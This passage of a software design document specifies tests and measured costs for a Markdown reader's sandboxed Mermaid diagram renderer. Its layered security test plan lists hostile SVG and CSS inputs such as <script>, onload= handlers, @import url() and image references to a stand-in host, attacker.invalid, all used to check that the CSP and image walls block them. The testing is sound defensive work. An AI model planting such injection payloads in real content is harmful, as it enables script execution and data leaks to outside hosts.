   coloured; diff rows coloured; callouts boxed; inline pills. Light and dark; flip pages; Show source; Open
   full size; Copy.
2. Read-aloud across a callout: it says "Warning", and the highlight stays on the right blocks.
3. Open a PDF's Markdown view: its fences use the same block. If no real PDF yields a fence, say that this
   surface was proven by component tests only.
4. **Each safety layer proven on its own** (amended 2026-11-28). A clean end-to-end run can't show which layer
   did the blocking:
   - the locked keys strip `themeCSS` before the frame's CSP ever sees a `url()`;
   - a fetch during drawing would happen inside the frame, before any `<img>` exists.

   So each layer is tested with the layers in front of it switched off. The hostile set covers `url()` and
   `@import` styles, fake comments hidden in fragment `url()`s, `onerror`/`<script>` labels, `click` hrefs, an
   oversized diagram and an oversized edge count.

   | Layer | Setup | Pass |
   |---|---|---|
   | Locked keys (§6.3) | Real frame, the `themeCSS`/`fontFamily` directives | The returned SVG **string** contains no `attacker.invalid` |
   | Frame CSP (wall 1) | Locally, not shipped: `SECURE_KEYS` cut back to Mermaid's defaults so `themeCSS` gets through | A CSP violation is logged, zero requests to `attacker.invalid`; restore and `git diff --exit-code` |
   | Image wall (wall 2) | Skip the frame: hand-written hostile SVGs go straight through the app's blob → `<img>` path. They contain `<script>`, `onload=`, `<image href="https://attacker.invalid/…">`, `<style>@import url(…)</style>`, and `<foreignObject>` holding a remote `<img>`. | Zero requests, `window.__pwned` unset, in Chromium, Firefox and WebKit |
   | End to end | Open `hostile-mermaid.md` in the app | Zero requests except the app's own and `/mermaid/*`; canary unset in page and frame |

   The renderer frame's own checks (scripts load under the `'self'` CSP, a diagram draws, the plain-label SVG
   shows as an `<img>`, the frame is off-screen and hidden) run in all three engines as soon as the frame
   exists, not at the end. `'self'` in an opaque-origin frame and WebKit are the two largest unknowns, and
   iPhone is required.
5. Chat with a real model:
   - "draw the sign-in flow as a sequence diagram" draws after the reply finishes;
   - a reply with a broken diagram shows the error, and Fix diagram sends a visible turn that gets a corrected
     diagram;
   - Talk and phone prompts carry no diagram rule.
6. `vite build`: Mermaid isn't in any chunk, `/mermaid/*` is in `dist/`, and the lowlight growth is reported.
   Then `vite preview` with the sample's `img-src 'self' data: blob:` header set: diagrams still show.

## 10. Measured costs and the efficiency decisions they drive (2026-11-28)

Measured in scratch, outside the repo. Mermaid 12.4.0 classic build, headless Chromium 1217, desktop CPU (this
machine has no working GPU). The owner's private sample was used locally and nothing from it was copied into
the repo.

| What | Measured | Decision |
|---|---|---|
| lowlight + the 21 languages in 5.3 (esbuild, minified) | 94,333 B; **29,511 B gzipped** | Own lazy chunk, `import()`ed when a reader or chat surface mounts (not on PDF-only use). After that, highlighting is synchronous. |
| `mermaid-12.4.0.min.js` | 5,756,654 B; **1,658,935 B gzipped** | Loaded only by the renderer frame, on the first diagram in a tab. Versioned filename, and the frame files are content-hashed too, so the sample nginx config can mark `/mermaid/` `Cache-Control: public, max-age=31536000, immutable` and add `gzip_types application/javascript` (documented, optional; no cache rule is required for correctness). |
| Script parse + start-up | 133–143 ms; `initialize` 2 ms | One frame per tab, kept for the session: paid once. |
| Draw time, sample's 4 diagrams | 281 / 37 / 35 / 20 ms plain labels (245 / 37 / 31 / 22 ms HTML). The first includes warm-up. | Queue is fine. Draw only near the viewport. Phone CPUs will be several times slower; the WebKit walk records real numbers at phone size. |
| Drawing size | 33–73 KB per SVG | LRU cap by bytes (6.4). |
| `<img>` of a `width="100%"` SVG | Stretched a small diagram to the full width in the screenshot | Confirms 6.3: set pixel `width`/`height` from `viewBox` before returning. |
| Plain labels, `flowchart LR` edge label "node_modules (playwright + axe)" | Wrapped and overlapped the next label line | Builder investigates the Mermaid wrapping options for plain labels. Acceptance: no overlapping text in the fixture. If config can't fix it, record it as a Mermaid limitation and show the HTML-labels switch fixes it on desktop. |
| Memory (JS heap, CDP, after garbage collection) | Blank page 0.6 MB; Mermaid loaded 3.4 MB; after the 4 sample diagrams 14.4 MB; after 80 more draws, alternating themes, 17.0 MB (about 33 KB per draw) | No meaningful leak in a session-long frame. The heap excludes compiled code and process overhead, so WebKit at phone width records the web-content process's memory with and without the frame. Decision: no idle teardown. The frame's share measured about 132 MB (over 100 MB in 3 of 4 runs), but removing the iframe gave back only 7 to 17 MB after 120 s, so teardown would not recover it. See §8, "Memory on a phone". |
| WebKit | Not measured: the cached WebKit build (2248) doesn't match the local Playwright (expects 2395) | Install the matching WebKit (`npx playwright install webkit`) when the frame is first built, and check it there. |

Already efficient by design:
- the reader stops remounting every block per sentence (5.6);
- chat highlighting is memoised per block;
- the theme and label mode are cache keys, so switching back is free;
- there is no per-diagram frame.

## 11. Left to the builder

File layout under `src/components/markdown/`, the exact language list beyond the minimum, palette values
(within the contrast rule), LRU size, toolbar and overlay look, loading placeholder, how `frame.js` is shipped
(public file vs plugin-emitted), and how the reader's components are made stable (5.6), as long as the
stability test passes.
